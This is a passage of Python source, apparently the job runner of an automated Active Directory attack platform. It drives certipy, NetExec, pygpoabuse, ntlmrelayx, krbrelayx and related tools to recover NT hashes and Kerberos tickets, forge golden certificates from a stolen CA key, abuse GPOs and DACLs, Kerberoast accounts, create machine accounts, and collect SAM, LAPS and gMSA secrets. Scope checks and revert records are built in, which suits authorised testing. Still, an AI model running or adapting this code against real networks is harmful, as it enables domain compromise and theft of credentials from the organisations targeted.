        written nowhere else on disk. certipy exits 0 on a refusal too, so the run is judged by what
        it recovered, not by the exit code."""
        result: dict = {"nt_hash": None, "lm_hash": None, "upn": None}
        try:
            try:
                pfx = base64.b64decode(req.certificate_b64, validate=True)
            except (ValueError, TypeError) as exc:
                job.update(status="failed", stderr="the certificate is not valid base64")
                raise ValueError("not base64") from exc
            pfx_path = workdir / certlogin.PFX_NAME
            pfx_path.write_bytes(pfx)
            out = await _exec(job, certlogin.build_argv(req, pfx_path=str(pfx_path)), workdir=workdir)
            if out is None:
                return
            got = certipy.parse_auth_outcome(out)
            result.update(nt_hash=got["nt_hash"], lm_hash=got["lm_hash"], upn=got["upn"])
            if got["nt_hash"] and got["ccache_path"]:
                cc = next((p for p in sorted(workdir.rglob("*.ccache"))
                           if p.name == Path(got["ccache_path"]).name), None)
                if cc and cc.is_file():
                    result["ccache_b64"] = base64.b64encode(cc.read_bytes()).decode("ascii")
                    result["ccache_name"] = cc.name
            if not got["nt_hash"]:
                lines = [line.strip() for line in out.splitlines() if line.strip()]
                result["error"] = next((line for line in reversed(lines)
                                        if "error" in line.lower() or "fail" in line.lower()), "")
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or result["error"]
                               or "the certificate did not authenticate: no hash came back")
                return
            job["cert_auth"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", cert_auth={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", cert_auth={}, stderr=job.get("stderr") or f"certificate login failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_mssql(job: dict, workdir: Path, req: mssql.MssqlRequest, lock: dict) -> None:
        """One NetExec mssql run: a read, a write on the server, or one command. The parsed result
        rides the job back (a command's output is the target's text, for the plan's artifact); no
        secret is recovered and nothing is written to disk here."""
        try:
            out = await _exec_nxc(job, mssql.build_argv(req), workdir=workdir)
            if out is None:
                return
            result = mssql.parse_mssql(req, out)
            job["mssql"] = result
            failed = result.get("error")
            if failed and job["status"] != "cancelled":
                # a refused login, a role that could not be granted, a command that did not run
                job.update(status="failed", mssql={}, stderr=job.get("stderr") or str(failed))
                return
            job["mssql"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", mssql={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", mssql={}, stderr=job.get("stderr") or f"mssql failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_coerce(job: dict, workdir: Path, req: relay.CoerceRequest, lock: dict) -> None:
        """One NetExec coerce_plus run, through _exec_nxc so a host that does not answer is a failure
        and not a coercion that "found nothing". The result is metadata only."""
        try:
            out = await _exec_nxc(job, relay.build_coerce_argv(req), workdir=workdir)
            if out is None:
                return
            job["coerce"] = {"sent": True, **relay.parse_coerce(out)}
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", coerce={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", coerce={}, stderr=job.get("stderr") or f"coercion failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_dns_records(job: dict, workdir: Path, req: dnsrecords.DnsRecordsRequest,
                              lock: dict) -> None:
        """One adidnsdump run: the domain's DNS records read over LDAP, written by the tool to a file
        in the workspace. The file is the result (names and addresses, the directory's own text);
        no file means the tool could not ask, and what it printed is the error."""
        result: dict = {}
        try:
            outfile = workdir / dnsrecords.OUTFILE
            out = await _exec(job, dnsrecords.build_dns_argv(req, outfile=str(outfile)), workdir=workdir)
            if out is None:
                return
            text = outfile.read_text(encoding="utf-8", errors="replace") if outfile.is_file() else ""
            result = dnsrecords.parse_dns_records(text, shown_error=out if not text else "")
            if result["error"] and job["status"] != "cancelled":
                job.update(status="failed", dns_records={}, stderr=job.get("stderr") or result["error"])
                return
            job["dns_records"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", dns_records={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", dns_records={}, stderr=job.get("stderr") or f"dns_records failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_gpo_abuse(job: dict, workdir: Path, req: gpoabuse.GpoAbuseRequest,
                            lock: dict) -> None:
        """One pygpoabuse run: a scheduled task written into a GPO, or its removal. The write is NOT
        reverted here: the change record says it is left in place, with the masked command that
        removes it. The tool exits 0 on some failures, so its own success line is what counts."""
        result: dict = {"operation": req.operation.value}
        try:
            out = await _exec(job, gpoabuse.build_gpo_argv(req), workdir=workdir)
            if out is None:
                return
            result = gpoabuse.parse_gpo(req, out)
            failed = result.get("error")
            if failed and job["status"] != "cancelled":
                job.update(status="failed", gpo_abuse={}, stderr=job.get("stderr") or str(failed))
                return
            if req.operation is gpoabuse.GpoOperation.add:
                result["manual_revert"] = gpoabuse.cleanup_command(req)
                result["change"] = gpoabuse.gpo_change_record(req, str(result.get("task") or ""))
                result["left_open"] = True
            job["gpo_abuse"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", gpo_abuse={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", gpo_abuse={}, stderr=job.get("stderr") or f"gpo_abuse failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_esc5(job: dict, workdir: Path, req: esc5.Esc5Request, lock: dict) -> None:
        """ESC5, the golden certificate, as one job: `certipy ca -backup` takes the CA's certificate
        and private key off its host (a service the tool creates there, starts and deletes);
        `certipy req` takes a certificate of the login's own to forge from; `certipy forge` writes
        a certificate for the account named. Both certificates are KEY MATERIAL: they leave inside
        the job result for the core to put in the depot, and the workspace that held them is
        shredded. The change record says what the backup did on the host."""
        result: dict = {"ca": req.ca, "upn": req.upn, "backed_up": False, "forged": False,
                        "cleaned_up": False}

        async def failed(why: str) -> None:
            if job["status"] != "cancelled":
                job.update(status="failed", esc5={}, stderr=job.get("stderr") or why)

        try:
            out = await _exec(job, esc5.build_backup_argv(req), workdir=workdir)
            if out is None:
                return
            b = esc5.parse_backup(out)
            result["cleaned_up"] = b["cleaned_up"]
            result["change"] = esc5.host_change_record(req, b["cleaned_up"])
            key = esc5.file_inside(workdir, b["key_path"]) if b["backed_up"] else None
            if key is None:
                await failed(b["error"] or "the backup's file was not where the tool said it wrote it")
                return
            result["backed_up"] = True
            result["ca_key_b64"] = esc5.file_b64(key)
            template: str | None = None
            if req.template:
                t_out = await _exec(job, esc5.build_template_argv(req), workdir=workdir)
                if t_out is None:
                    return
                t = esc5.parse_template_request(t_out)
                taken = esc5.file_inside(workdir, t["template_path"]) if t["issued"] else None
                if taken is None:
                    await failed(t["error"] or "the template certificate was not where the tool said it wrote it")
                    return
                template = str(taken)
                result["template"] = req.template
            f_out = await _exec(job, esc5.build_forge_argv(str(key), req, template_path=template),
                                workdir=workdir)
            if f_out is None:
                return
            f = esc5.parse_forge(f_out)
            forged = esc5.file_inside(workdir, f["forged_path"]) if f["forged"] else None
            if forged is None:
                await failed(f["error"] or "the forged certificate was not where the tool said it wrote it")
                return
            result.update(forged=True, forged_b64=esc5.file_b64(forged))
            job["esc5"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", esc5={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", esc5={}, stderr=job.get("stderr") or f"esc5 failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_ad_account(job: dict, workdir: Path, req: adaccount.AccountRequest,
                             lock: dict) -> None:
        """One `certipy account` run: a read of an account's naming attributes, the creation of a
        computer account, or a change to an account's SPNs, DNS name or sAMAccountName. An update
        reads the account first, in the same job, so the change can be put back. On a create the
        new account's password is made HERE, passed to the tool, and comes back inside the job for
        the core to put in the depot: KEY MATERIAL, written nowhere on disk. The writes are not
        reverted here: the change record says so and carries the masked command that undoes them."""
        result: dict = {"action": req.action.value}
        try:
            before: dict = {}
            if req.action is adaccount.Action.update:
                read = req.model_copy(update={"action": adaccount.Action.read, "dns": None,
                                              "spns": None, "sam": None})
                read_out = await _exec(job, adaccount.build_argv(read), workdir=workdir)
                if read_out is None:
                    return
                held = adaccount.parse_read(read_out)
                if not held.get("found"):
                    if job["status"] != "cancelled":
                        job.update(status="failed", ad_account={}, stderr=job.get("stderr") or (
                            held.get("error") or f"the account {req.user} could not be read, so it was not changed"))
                    return
                before = adaccount._before_of(held)
            if req.action is adaccount.Action.create:
                req = req.model_copy(update={"computer_password": secrets.token_urlsafe(24)})
            out = await _exec(job, adaccount.build_argv(req), workdir=workdir)
            if out is None:
                return
            result = adaccount.parse_account(req, out)
            failed = result.get("error")
            if failed and job["status"] != "cancelled":
                # a refused login, a quota used up, a name that exists, an account not found
                job.update(status="failed", ad_account={}, stderr=job.get("stderr") or str(failed))
                return
            account = result.get("account") or req.user
            if req.action is adaccount.Action.update:
                result["before"] = before
                result["renamed_to"] = req.sam or ""      # a name without the $ is the noPac state
                result["manual_revert"] = adaccount.revert_command(req, before)
            if req.action is adaccount.Action.create and result.get("created"):
                result["manual_revert"] = addcomputer.manual_delete_command(
                    req.domain, req.username, req.dc_ip, account)
            if req.action is not adaccount.Action.read:
                changed = sorted(result.get("cleared") or []) + sorted(result.get("set") or []) \
                    if req.action is adaccount.Action.update else ["sAMAccountName", "dNSHostName",
                                                                   "servicePrincipalName"]
                result["change"] = {
                    "kind": "account_attributes" if req.action is adaccount.Action.update
                    else "computer_account",
                    "object": account, "value": ", ".join(changed),
                    "revert_hint": result.get("manual_revert"), "reverted": False}
                result["left_open"] = True
            job["ad_account"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", ad_account={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", ad_account={}, stderr=job.get("stderr") or f"ad_account failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_addcomputer(job: dict, workdir: Path, req: addcomputer.AddComputerRequest,
                              lock: dict) -> None:
        """Create or delete a machine account with addcomputer.py. One exec, one directory write that
        is NOT reverted here: the account is meant to stay (add) or is gone (delete). On success of an
        add the job carries the new account's password, generated by the tool and printed by it; it is
        KEY MATERIAL, read here in memory for the core to put in the depot, and written nowhere on
        disk. The change record says the write is left in place, with the masked command that undoes it."""
        result: dict = {"operation": req.operation.value}
        try:
            out = await _exec(job, [addcomputer.BINARY, *addcomputer.build_argv(req)], workdir=workdir)
            if out is None:
                return
            if req.operation is addcomputer.Operation.delete:
                r = addcomputer.parse_delete(out)
                result.update(removed=r["removed"], computer=r["computer"], error=r["error"])
                if not r["removed"]:
                    if job["status"] != "cancelled":
                        job.update(status="failed", stderr=job.get("stderr") or (r["error"] or "the account was not deleted"))
                    return
                result["change"] = addcomputer.change_record(req, r["computer"] or "")
                result["change"]["reverted"] = True
            else:
                r = addcomputer.parse_add(out)
                result.update(added=r["added"], computer=r["computer"], error=r["error"])
                if r["added"] and r["computer_password"]:
                    result["computer_password"] = r["computer_password"]
                    result["change"] = addcomputer.change_record(req, r["computer"] or "")
                    result["change"]["reverted"] = False
                    result["left_open"] = True
                else:
                    if job["status"] != "cancelled":
                        job.update(status="failed", stderr=job.get("stderr") or (r["error"] or "the account was not created"))
                    return
            job["addcomputer"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", addcomputer={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", addcomputer={}, stderr=job.get("stderr") or f"addcomputer failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_dacl(job: dict, workdir: Path, req: dacl.DaclRequest, lock: dict) -> None:
        """DACL/ACL abuse. Each operation is an AD WRITE paired with its exact inverse, reverted in
        this one job: grant_rights (remove the ACE), grant_ownership (restore the prior owner, read
        first), add_group_member (remove the member), force_change_password (restore the prior hash
        IFF known -- otherwise the reset is not reversible and that is said plainly, never faked),
        targeted_kerberoast (self-reverting: it writes a temp SPN, roasts, removes the SPN internally).
        A failed revert is LOUD. The roast hashes are secrets that ride the job back for the depot."""
        setup_parse = {
            dacl.DaclOperation.grant_rights: dacl.parse_dacl_modify,
            dacl.DaclOperation.grant_ownership: dacl.parse_owner_modify,
            dacl.DaclOperation.force_change_password: dacl.parse_changepw,
            dacl.DaclOperation.add_group_member: dacl.parse_modify_group,
            dacl.DaclOperation.remove_rights: dacl.parse_dacl_modify,
            dacl.DaclOperation.restore_ownership: dacl.parse_owner_modify,
            dacl.DaclOperation.remove_group_member: dacl.parse_modify_group,
        }
        result: dict = {"operation": req.operation.value, "setup_ok": False, "reverted": False,
                        "revert_failed": False, "revert_detail": "", "manual_revert": None,
                        "self_reverting": req.is_self_reverting(), "hashes": [], "change": {}}
        original_owner_sid = None
        setup_done = False
        try:
            if req.operation is dacl.DaclOperation.grant_ownership:
                read_out = await _exec(job, dacl.build_owner_read_argv(req), workdir=workdir)
                if read_out is None:
                    return
                original_owner_sid = dacl.parse_owner_read(read_out).get("owner_sid")
                if not original_owner_sid:
                    # Nothing has been written yet. The write is what cannot be undone without this
                    # SID, so it does not happen: the old code wrote first and found out in the revert.
                    if job["status"] != "cancelled":
                        job.update(status="failed",
                                   stderr=job.get("stderr") or f"the current owner of {req.target} could not be read; nothing was written")
                    return
            setup_out = await _exec(job, dacl.build_setup_argv(req), workdir=workdir)
            if setup_out is None:
                return
            if req.is_self_reverting():
                kr = dacl.parse_targeted_kerberoast(setup_out)
                result["setup_ok"] = kr["ok"]
                result["hashes"] = kr.get("hashes", [])
                if kr["spn_left"]:
                    # The tickets were roasted and a change is still on these accounts. Loot and a
                    # loud warning, like the other tools: never a clean "done" over an open window.
                    result["revert_failed"] = True
                    result["revert_detail"] = "temporary SPN not removed: " + ", ".join(kr["spn_left"])
                    result["manual_revert"] = " ".join(dacl.spn_left_hint(user) for user in kr["spn_left"])
                elif not kr["ok"]:
                    result["error"] = kr["error"]
            else:
                result["setup_ok"] = setup_parse[req.operation](setup_out)["ok"]
                if not result["setup_ok"]:
                    # the tool's own words for why (it prints them and exits 0), not only "did not apply"
                    result["error"] = _tool_failure(setup_out)
            if not result["setup_ok"]:
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or result.get("error")
                               or "the DACL write did not apply")
                return
            if req.is_inverse():   # the write came off: this run was the revert
                result["reverted"] = True
                setup_done = False
            elif req.is_left_open():   # kept on purpose: a later plan uses what it gave
                result["left_open"] = True
                if original_owner_sid:
                    result["original_owner"] = original_owner_sid   # what restore_ownership needs
                setup_done = False
            else:
                setup_done = not req.is_self_reverting()
            if setup_done:
                await _dacl_teardown(job, req, result, original_owner_sid, setup_parse, workdir)
                setup_done = False
            result["change"] = dacl.change_descriptor(req, original_owner_sid=original_owner_sid)
            # A self-reverting operation counts as reverted only if nothing is left behind.
            result["change"]["reverted"] = (bool(result.get("reverted")) if not req.is_self_reverting()
                                            else not result.get("revert_failed"))
            if result["change"]["reverted"] is False:   # a kept write: the command that closes it, masked
                result["manual_revert"] = dacl.manual_revert_command(req, original_owner_sid=original_owner_sid)
            job["dacl"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", dacl={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", dacl={}, stderr=job.get("stderr") or f"dacl abuse failed: {exc}")
        finally:
            if setup_done:  # write applied but revert never ran: close it now
                try:
                    await _dacl_teardown(job, req, result, original_owner_sid, setup_parse, workdir)
                except Exception:
                    result["revert_failed"] = True
                if result.get("revert_failed"):
                    result.setdefault("manual_revert",
                                      dacl.manual_revert_command(req, original_owner_sid=original_owner_sid))
                    job["dacl"] = result
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def _dacl_teardown(job: dict, req: dacl.DaclRequest, result: dict,
                             original_owner_sid: str | None, setup_parse: dict, workdir: Path) -> None:
        """Run the operation's inverse. build_revert_argv returns None when no deterministic revert
        exists (a password reset with no prior hash): then the change is recorded as not reversible,
        honestly, never flagged reverted. Any other failure is LOUD (revert_failed + manual command)."""
        argv = dacl.build_revert_argv(req, original_owner_sid=original_owner_sid)
        if argv is None:
            result["reverted"] = False
            if req.operation is dacl.DaclOperation.force_change_password:
                result["revert_detail"] = "password reset cannot be undone without the prior hash"
            return
        out = await _exec(job, argv, workdir=workdir)
        if out is None:
            result["revert_failed"] = True
            result["manual_revert"] = dacl.manual_revert_command(req, original_owner_sid=original_owner_sid)
            return
        ok = setup_parse[req.operation](out)["ok"]
        result["reverted"], result["revert_detail"] = ok, "revert applied" if ok else ""
        if not ok:
            result["revert_failed"] = True
            result["manual_revert"] = dacl.manual_revert_command(req, original_owner_sid=original_owner_sid)

    def _workspace(sid: str, *, memory: bool = False) -> Path:
        """The one directory a job owns: its tools run in it, and their HOME, TMPDIR and nxc state
        live inside it (tool_env). It is shredded when the job ends, however it ends (_supervise).

        `memory` prefers a tmpfs mount (/dev/shm) for jobs whose loot is small and secret -- a minted
        PFX, a forged ticket -- so it never touches disk. The tmpfs is small (64 MB by default) and
        a dump runs to hundreds of MB, so everything else stays on disk, where _shred overwrites
        before it removes. tmpfs absent or full means the disk, never an error."""
        prefix = f"th-{sid}-"
        if memory and os.path.isdir("/dev/shm") and os.access("/dev/shm", os.W_OK):
            with contextlib.suppress(OSError):
                return Path(tempfile.mkdtemp(prefix=prefix, dir="/dev/shm"))
        return Path(tempfile.mkdtemp(prefix=prefix))

    async def _drain_relay(sid: str, proc: asyncio.subprocess.Process) -> None:
        """Keep the listener's combined output (stderr folded into stdout) in an in-RAM capped buffer
        for parsing. Never written to disk, never returned raw. If the listener dies while we still
        think it is up, mark the session failed."""
        rec = relays[sid]
        try:
            while True:
                try:
                    raw = await proc.stdout.readline()
                except ValueError:
                    # A line longer than the reader's buffer. Without this the reader would stop for
                    # good and the listener, its pipe no longer drained, would block while the session
                    # still said "listening". The line is progress at most; skip it and keep draining.
                    continue
                if not raw:
                    break
                rec["stdout"] = (rec["stdout"] + raw.decode("utf-8", errors="replace"))[-262144:]
        finally:
            with contextlib.suppress(Exception):
                await proc.wait()
            if rec["status"] == "listening":
                rec.update(status="failed", note=f"listener exited unexpectedly (rc={proc.returncode})")

    def _relay_collect(rec: dict) -> dict:
        """Read everything the session produced: SAM hashes from the loot files, any PFX bytes
        (base64), and the parsed stdout outcome (ChangeRecords + secret stdout fields). This payload
        goes to the CORE (over the local runner channel, like DCSync's hashes), which stores the
        secrets in the depot and records the AD-write metadata; the runner then shreds. Nothing here
        is written to disk or kept on the record."""
        workdir = Path(rec["workdir"])
        outcome = relay.parse_relay_outcome(rec["stdout"])
        # rglob (not glob): today ntlmrelayx writes SAM files + PFX to the workdir root, but a
        # future scenario writing to a subdir must not silently drop loot. Keyed by filename.
        hashes: list[dict] = []
        for samfile in sorted(workdir.rglob("*_samhashes")):
            host = samfile.name.rsplit("_samhashes", 1)[0]
            hashes += relay.parse_sam_hashes(samfile.read_text(encoding="utf-8", errors="replace"), host=host)
        pfx: dict[str, str] = {}
        for pfxfile in sorted(workdir.rglob("*.pfx")):
            pfx[pfxfile.name] = base64.b64encode(pfxfile.read_bytes()).decode("ascii")
        # The relayed LDAP dump writes the LAPS and gMSA passwords to files of their own; and an
        # smb_exec relay prints its command's output. All three were dropped before (the files were
        # shredded unread), so a dump "found nothing" however much it had read.
        laps: list[dict] = []
        for dump in sorted(workdir.rglob("laps-dump-*")):
            laps += relay.parse_laps_dump(dump.read_text(encoding="utf-8", errors="replace"))
        gmsa: list[dict] = []
        for dump in sorted(workdir.rglob("gmsa-dump-*")):
            gmsa += relay.parse_gmsa_dump(dump.read_text(encoding="utf-8", errors="replace"))
        # What an mssql_query relay's statements printed, and the files a relayed SCCM DP attack
        # downloaded into its loot directory: both were dropped before.
        files, files_skipped = relay.parse_dp_loot(workdir)
        return {"hashes": hashes, "pfx": pfx, "outcome": outcome, "laps": laps, "gmsa": gmsa,
                "exec_output": relay.parse_exec_output(rec["stdout"]),
                "query_output": relay.parse_query_output(rec["stdout"]),
                "files": files, "files_skipped": files_skipped}

    def _relay_krb_collect(rec: dict) -> dict:
        """Everything a krbrelayx export-mode listener captured: every .ccache under its loot
        directory, base64'd, plus krbrelayx's own metadata lines. The bytes are KEY MATERIAL and go
        straight back to the core's depot; the runner keeps none and shreds the workspace after."""
        parsed = relay.parse_krbrelayx(rec["stdout"])
        loot = Path(rec["workdir"]) / "loot"
        tickets: list[dict] = []
        found: set[str] = set()
        for ccache in sorted(loot.rglob("*.ccache")) if loot.exists() else []:
            try:
                data = ccache.read_bytes()
            except OSError:
                continue
            found.add(ccache.name)
            account, realm = relay.ticket_name_parts(ccache.name)
            pair = next((row for row in parsed["tickets"]
                         if account and row.get("account", "").lower() == account.lower()),
                        parsed["tickets"][len(tickets)] if len(tickets) < len(parsed["tickets"]) else {})
            tickets.append({"name": ccache.name, "b64": base64.b64encode(data).decode("ascii"),
                            "account": account or pair.get("account", ""),
                            "realm": realm or pair.get("realm", ""),
                            "service": pair.get("service", "")})
        # A ticket krbrelayx says it saved but whose file cannot be read is still reported, without
        # bytes: the core warns instead of reading a clean stop as "nothing came in".
        for row in parsed["tickets"]:
            prefix = f"{row.get('account', '')}@{row.get('realm', '')}".lower()
            if prefix.strip("@") and not any(name.lower().startswith(prefix) for name in found):
                tickets.append({"name": "", "b64": None, **row})
        return {"tickets": tickets, "outcome": {"tickets": parsed["tickets"], "error": parsed["error"]}}

    def _relay_safe_status(rec: dict) -> dict:
        """The status a poll may see: liveness + the AD-write METADATA, never a secret. Parses the
        buffer but drops the secret-bearing fields (passwords, PFX paths, cert ids)."""
        outcome = relay.parse_relay_outcome(rec["stdout"])
        status = {
            "id": rec["id"], "status": rec["status"], "scenario": rec["scenario"],
            "started": rec["started"], "note": rec.get("note", ""),
            "changes": outcome["changes"],                       # metadata only (rbcd/computer/shadowcred)
            "sam_done": outcome["sam_done"], "lsa_done": outcome["lsa_done"],
            "exec_done": outcome["exec_done"],
            "cert_minted": outcome["adcs"] is not None
            or bool((outcome["shadowcred"] or {}).get("pfx_path")),
            "computer_added": outcome["computer"] is not None,
            "adcs_services": relay.parse_adcs_services(rec["stdout"]),   # metadata: where to relay for a cert
            "landed": any([outcome["sam_done"], outcome["lsa_done"], outcome["exec_done"],
                           outcome["computer"] is not None, bool(outcome["changes"]),
                           bool(outcome["adcs"]), bool(outcome.get("shadowcred")),
                           "Executed specified command" in rec["stdout"],
                           "LAPS passwords" in rec["stdout"], "gMSA passwords" in rec["stdout"],
                           "Executing SQL:" in rec["stdout"], "DONE - attack finished" in rec["stdout"]]),
        }
        if rec.get("scenario") == relay.Scenario.mitm6.value:
            status["poisoning"] = rec["status"] == "listening"
            status["landed"] = status["landed"] or any(
                marker in rec["stdout"] for marker in ("Sent spoofed reply", "Sent SOA reply"))
        if rec.get("scenario") == "krbrelayx":
            # principals and services only: the ticket bytes are never read for a status poll
            caught = relay.parse_krbrelayx(rec["stdout"])
            status["tickets"] = caught["tickets"]
            status["landed"] = status["landed"] or bool(caught["tickets"])
        if responder.is_responder(str(rec["scenario"])):
            # counts and the names asked for: a poll never sees a capture. The database is read
            # while the process writes to it; a moment it cannot be read is said, not hidden.
            try:
                status["responder"] = responder.summarize(
                    responder.read_session(Path(rec["workdir"]) / "responder"))
            except Exception as exc:  # noqa: BLE001 -- a poll must not fail the status
                status["responder"] = {"unavailable": type(exc).__name__}
        return status

    # -- what the runner checks before it starts anything ---------------------------------------
    # One helper per endpoint, all the same shape: the addresses the scope policy and the egress
    # lock are checked against. Every one returns at least one literal address or refuses.

    def _address(value, what: str) -> str:
        """One literal address, or a refusal. The runner resolves nothing and assumes nothing: a
        hostname cannot be checked against a scope policy built on addresses, so it is refused here
        rather than run unchecked. The core refuses it first; this is the independent floor."""
        try:
            return str(ipaddress.ip_address(str(value).strip()))
        except ValueError:
            raise HTTPException(
                409, f"{what} as an IP address so scope and egress can be checked. Nothing was sent.")

    def _collect_targets(req: sharphound.SharphoundRequest) -> list[str]:
        """The addresses checked before a collection: the nameserver (the DC) is mandatory; a domain
        controller or global catalog given as an address is checked as well, a hostname is skipped."""
        if not req.nameserver:
            raise HTTPException(409, "collection needs a nameserver (the DC's IP) so egress can be checked")
        targets = {_address(req.nameserver, "collection needs the nameserver")}
        for host in (req.domain_controller, req.global_catalog):
            if host:
                with contextlib.suppress(HTTPException):
                    targets.add(_address(host, ""))
        return sorted(targets)

    def _enum_targets(req: netexec.ReconSpec) -> list[str]:
        return [_address(req.domain_controller, "enum needs the domain controller")]

    def _certipy_targets(req) -> list[str]:
        return [_address(req.dc_ip, "certipy needs dc_ip")]

    def _kerberoast_targets(req: kerberoast.KerberoastRequest) -> list[str]:
        return [_address(req.domain_controller, "kerberoast needs the domain controller")]

    def _spray_targets(req: spray.SprayRequest) -> list[str]:
        return [_address(req.domain_controller, "spray needs the domain controller")]

    def _gpp_targets(req: gpp.GppRequest) -> list[str]:
        return [_address(req.dc_ip, "gpp needs dc_ip")]

    def _spider_targets(req: spider.SpiderRequest) -> list[str]:
        return [_address(req.target, "spider needs the target")]

    def _dcsync_targets(req: dcsync.DcsyncRequest) -> list[str]:
        return [_address(req.domain_controller, "dcsync needs the domain controller")]

    def _ldap_enum_targets(req: ldap_enum.LdapEnumRequest) -> list[str]:
        return [_address(req.dc_ip, "ldap_enum needs dc_ip")]

    def _dns_records_targets(req) -> list[str]:
        """Both tools talk to one address: the domain controller (LDAP, and SYSVOL over SMB)."""
        return [_address(req.dc_ip, "the domain controller's address is needed")]

    def _esc5_targets(req: esc5.Esc5Request) -> list[str]:
        """The CA host is written to (code execution); the domain controller is asked for the login."""
        return [_address(req.ca_host, "the backup runs on the CA host: its address"),
                _address(req.dc_ip, "the login goes through the domain controller: its address")]

    def _ad_account_targets(req: adaccount.AccountRequest) -> list[str]:
        return [_address(req.dc_ip, "an account edit talks to the domain controller: its address")]

    def _addcomputer_targets(req: addcomputer.AddComputerRequest) -> list[str]:
        """SAMR goes to the DC over SMB; LDAPS to the same DC. One address either way."""
        return [_address(req.dc_ip, "addcomputer needs dc_ip")]

    def _dacl_targets(req: dacl.DaclRequest) -> list[str]:
        return [_address(req.dc_ip, "dacl needs dc_ip")]

    def _shadowcred_targets(req: shadowcred.ShadowCredRequest) -> list[str]:
        return [_address(req.dc_ip, "shadowcred needs dc_ip")]

    def _delegation_targets(req: delegation.DelegationRequest) -> list[str]:
        return [_address(req.dc_ip, "delegation needs dc_ip")]

    def _remote_exec_targets(req: remote_exec.RemoteExecRequest) -> list[str]:
        """The host, and for a Kerberos login the domain controller too: the job talks to the KDC."""
        targets = [_address(req.host, "remote_exec needs the host")]
        if req.kerberos():
            targets.append(_address(req.dc_ip, "remote_exec with a Kerberos login needs the domain controller"))
        return targets

    def _lsass_targets(req: lsass.LsassRequest) -> list[str]:
        return [_address(req.host, "lsass needs the host")]

    def _dpapi_targets(req: dpapi.DpapiRequest) -> list[str]:
        return [_address(req.host, "dpapi needs the host")]

    def _web_targets(req: web.WebRequest) -> list[str]:
        """Every address a web request may touch: the probe/map targets, or the single request URL.
        A hostname is refused here as everywhere in the runner (it resolves nothing)."""
        if req.mode is web.Mode.request:
            host = urlsplit(req.url or "").hostname or ""
            return [_address(host, "web request needs its host as an address")]
        return [_address(web.target_parts(target)[0], "web targets are addresses")
                for target in req.targets]

    def _ticketer_targets(req: ticketer.TicketerRequest) -> list[str]:
        """The plan's policy target is the realm's DC. The offline kinds only gate scope, autonomy
        and the egress lock with it; diamond/sapphire also send Kerberos traffic to it."""
        return [_address(req.dc_ip, "ticketer needs dc_ip")]

    def _trust_abuse_targets(req: trust_abuse.TrustAbuseRequest) -> list[str]:
        """raiseChild finds the DC through the domain itself, so the runner cannot derive a target
        from the request: dc_ip is the policy target, and it has to be given."""
        return [_address(req.dc_ip, "trust abuse needs dc_ip")]

    def _fileread_targets(req: fileread.FileReadRequest) -> list[str]:
        """The host, and for a Kerberos login the domain controller too: the job talks to the KDC."""
        targets = [_address(req.host, "read_files needs the host")]
        if req.kerberos():
            targets.append(_address(req.dc_ip, "read_files with a Kerberos login needs the domain controller"))
        return targets

    def _keyscan_targets(req: KeyscanRequest) -> list[str]:
        """The jump host, and nothing else."""
        return [_address(req.host, "the host key scan needs the host")]

    def _snaffle_targets(req: snaffle.SnaffleRequest) -> list[str]:
